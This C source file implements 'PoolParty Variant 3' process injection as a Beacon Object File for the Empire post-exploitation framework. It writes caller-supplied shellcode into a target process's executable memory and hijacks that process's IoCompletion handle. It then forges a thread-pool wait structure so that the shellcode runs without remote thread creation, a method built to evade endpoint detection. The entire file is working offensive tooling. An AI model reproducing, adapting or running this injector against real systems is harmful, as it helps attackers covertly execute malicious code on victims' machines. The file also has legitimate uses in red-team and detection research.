/*
 * poolparty_v3.c — PoolParty Variant 3: TP_WAIT callback injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Allocates a TP_WAIT in the attacker process via
 * CreateThreadpoolWait with the shellcode address as the callback, writes the
 * FULL_TP_WAIT and an associated TP_DIRECT into the target, then triggers
 * execution by associating a local event with the target's IoCompletion port
 * via ZwAssociateWaitCompletionPacket and setting the event — no
 * CreateRemoteThread / NtCreateThreadEx needed.
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateEventW(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCWSTR);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$SetEvent(HANDLE);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$ZwSetIoCompletion(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$ZwAssociateWaitCompletionPacket(
    HANDLE, HANDLE, HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR, PBOOLEAN);

/* Threadpool API (KERNEL32) */
DECLSPEC_IMPORT PTP_WAIT WINAPI KERNEL32$CreateThreadpoolWait(PTP_WAIT_CALLBACK, PVOID, PTP_CALLBACK_ENVIRON);
DECLSPEC_IMPORT void     WINAPI KERNEL32$CloseThreadpoolWait(PTP_WAIT);

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS (0x001F0003)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/* Minimal thread-pool structs needed for TP_WAIT injection */
typedef struct _TPP_REFCOUNT        { volatile INT32 Refcount; } TPP_REFCOUNT;
typedef struct _TPP_PH_LINKS        { LIST_ENTRY Siblings; LIST_ENTRY Children; INT64 Key; } TPP_PH_LINKS;
typedef struct _TPP_ITE_WAITER      { struct _TPP_ITE_WAITER* Next; void* ThreadId; } TPP_ITE_WAITER;
typedef struct _TPP_ITE             { TPP_ITE_WAITER* First; } TPP_ITE;
typedef struct _TPP_FLAGS_COUNT     { union { struct { UINT64 Count:60; UINT64 Flags:4; }; INT64 Data; }; } TPP_FLAGS_COUNT;
typedef struct _TPP_BARRIER         { volatile TPP_FLAGS_COUNT Ptr; RTL_SRWLOCK WaitLock; TPP_ITE WaitList; } TPP_BARRIER;
typedef struct _TPP_CALLER          { void* ReturnAddress; } TPP_CALLER;
typedef struct _TP_CLEANUP_GROUP    {
    TPP_REFCOUNT Refcount; INT32 Released; RTL_SRWLOCK MemberLock;
    LIST_ENTRY MemberList; TPP_BARRIER Barrier;
    RTL_SRWLOCK CleanupLock; LIST_ENTRY CleanupList;
} TP_CLEANUP_GROUP;

typedef struct _TPP_CLEANUP_GROUP_MEMBER {
    TPP_REFCOUNT     Refcount;
    long             Padding_233;
    const void*      VFuncs;
    TP_CLEANUP_GROUP* CleanupGroup;
    void*            CleanupGroupCancelCallback;
    void*            FinalizationCallback;
    LIST_ENTRY       CleanupGroupMemberLinks;
    TPP_BARRIER      CallbackBarrier;
    void*            Callback;
    void*            Context;
    void*            ActivationContext;
    void*            SubProcessTag;
    GUID             ActivityId;
    struct { ULONG ThreadId; ULONG ThreadCreationTimeLow; } WorkOnBehalfTicket;
    void*            RaceDll;
    void*            Pool;
    LIST_ENTRY       PoolObjectLinks;
    volatile INT32   Flags;
    long             Padding_234;
    TPP_CALLER       AllocCaller;
    TPP_CALLER       ReleaseCaller;
    INT32            CallbackPriority;
    INT32            __PADDING__[1];
} TPP_CLEANUP_GROUP_MEMBER;

typedef union _TPP_WORK_STATE {
    union { INT32 Exchange; struct { UINT32 Insertable:1; UINT32 PendingCallbackCount:31; }; };
} TPP_WORK_STATE;

typedef struct _TP_TASK_CALLBACKS   { void* ExecuteCallback; void* Unposted; } TP_TASK_CALLBACKS;
typedef struct _TP_TASK             {
    TP_TASK_CALLBACKS* Callbacks; UINT32 NumaNode; UINT8 IdealProcessor; char Padding[3]; LIST_ENTRY ListEntry;
} TP_TASK;

typedef struct _FULL_TP_WORK {
    TPP_CLEANUP_GROUP_MEMBER CleanupGroupMember;
    TP_TASK Task;
    volatile TPP_WORK_STATE WorkState;
    INT32 __PADDING__[1];
} FULL_TP_WORK;

typedef struct _TPP_PH { TPP_PH_LINKS* Root; } TPP_PH;

typedef struct _FULL_TP_TIMER {
    FULL_TP_WORK       Work;
    RTL_SRWLOCK        Lock;
    union {
        TPP_PH_LINKS   WindowEndLinks;
        LIST_ENTRY     ExpirationLinks;
    };
    TPP_PH_LINKS       WindowStartLinks;
    INT64              DueTime;
    TPP_ITE            Ite;
    UINT32             Window;
    UINT32             Period;
    UINT8              Inserted;
    UINT8              WaitTimer;
    UINT8              TimerStatus;
    UINT8              BlockInsert;
    INT32              __PADDING__[1];
} FULL_TP_TIMER;

typedef struct _TP_TASK_CALLBACKS_V   { void* ExecuteCallback; void* Unposted; } TP_TASK_CALLBACKS_V;

typedef struct _TP_DIRECT_BOF3 {
    TP_TASK    Task;
    UINT64     Lock;
    LIST_ENTRY IoCompletionInformationList;
    void*      Callback;
    UINT32     NumaNode;
    UINT8      IdealProcessor;
    char       Padding[3];
} TP_DIRECT_BOF3, *PTP_DIRECT_BOF3;

typedef struct _FULL_TP_WAIT {
    FULL_TP_TIMER     Timer;
    void*             Handle;
    void*             WaitPkt;      /* the wait completion packet handle */
    void*             NextWaitHandle;
    LARGE_INTEGER     NextWaitTimeout;
    TP_DIRECT_BOF3    Direct;
    UINT8             WaitFlags;
    char              __PADDING__[7];
} FULL_TP_WAIT, *PFULL_TP_WAIT;

/* ── Generic handle-hijacker ─────────────────────────────────────────── */
static HANDLE HijackHandleByTypeName(HANDLE hProcess, const wchar_t* targetType,
                                     int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaTPWait: implements PoolParty Variant 3.
 *
 * Adapted from RemoteTpWaitInsertion::SetupExecution().
 *
 * Creates a local TP_WAIT with the shellcode address as callback, writes
 * the FULL_TP_WAIT and its embedded TP_DIRECT into the target, then
 * triggers execution via ZwAssociateWaitCompletionPacket + SetEvent.
 */
static BOOL InjectViaTPWait(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    (void)shellcodeLen;

    /* Step 1: Hijack the target's IoCompletion handle */
    wchar_t ioType[13] = { L'I',L'o',L'C',L'o',L'm',L'p',L'l',L'e',
                           L't',L'i',L'o',L'n',L'\0' };
    HANDLE hIoCompletion = HijackHandleByTypeName(hProcess, ioType, 12, IO_COMPLETION_ALL_ACCESS);
    if (!hIoCompletion) return FALSE;

    /* Step 2: Create local TP_WAIT with shellcode as callback */
    PTP_WAIT pTpWait = KERNEL32$CreateThreadpoolWait(
        (PTP_WAIT_CALLBACK)pShellcode, NULL, NULL);
    if (!pTpWait) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateThreadpoolWait failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created TP_WAIT structure associated with the shellcode\n");

    PFULL_TP_WAIT pLocalWait = (PFULL_TP_WAIT)(void*)pTpWait;

    /* Step 3: Allocate remote FULL_TP_WAIT */
    PFULL_TP_WAIT pRemoteWait = (PFULL_TP_WAIT)KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(FULL_TP_WAIT),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!pRemoteWait) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(FULL_TP_WAIT) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseThreadpoolWait(pTpWait);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated FULL_TP_WAIT in target at %p\n", pRemoteWait);

    /* Write the local FULL_TP_WAIT to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteWait, pLocalWait, sizeof(FULL_TP_WAIT), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(FULL_TP_WAIT) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteWait, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolWait(pTpWait);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written FULL_TP_WAIT structure to target process\n");

    /* Step 4: Create a local auto-reset event */
    HANDLE hEvent = KERNEL32$CreateEventW(NULL, FALSE, FALSE, NULL);
    if (!hEvent) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateEventW failed: %lu\n", KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteWait, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolWait(pTpWait);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    /* Step 5: Associate event with the target's IoCompletion port via the TP_WAIT packet.
     *
     * ZwAssociateWaitCompletionPacket(
     *   WaitCompletionPacketHandle = pLocalWait->WaitPkt,
     *   IoCompletionHandle         = hIoCompletion,
     *   TargetObjectHandle         = hEvent,
     *   KeyContext                 = &pRemoteWait->Direct  (the embedded Direct field in the
     *                                                       already-written FULL_TP_WAIT;
     *                                                       no separate TP_DIRECT allocation needed)
     *   ApcContext                 = pRemoteWait,
     *   IoStatus                   = 0,
     *   IoStatusInformation        = 0,
     *   AlreadySignaled            = NULL)
     */
    NTSTATUS status = NTDLL$ZwAssociateWaitCompletionPacket(
        (HANDLE)pLocalWait->WaitPkt,
        hIoCompletion,
        hEvent,
        &pRemoteWait->Direct,
        pRemoteWait,
        0,
        0,
        NULL);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] ZwAssociateWaitCompletionPacket failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hEvent);
        KERNEL32$VirtualFreeEx(hProcess, pRemoteWait, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolWait(pTpWait);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Associated event with target IoCompletion port via TP_WAIT packet\n");

    /* Step 7: Signal the event to queue a packet to the IoCompletion port */
    KERNEL32$SetEvent(hEvent);

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Set event — packet queued to target IoCompletion port\n");

    KERNEL32$CloseHandle(hEvent);
    KERNEL32$CloseThreadpoolWait(pTpWait);
    KERNEL32$CloseHandle(hIoCompletion);

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 3: trigger execution via TP_WAIT callback overwrite */
    if (!InjectViaTPWait(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TP_WAIT injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v3 (TP_WAIT): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
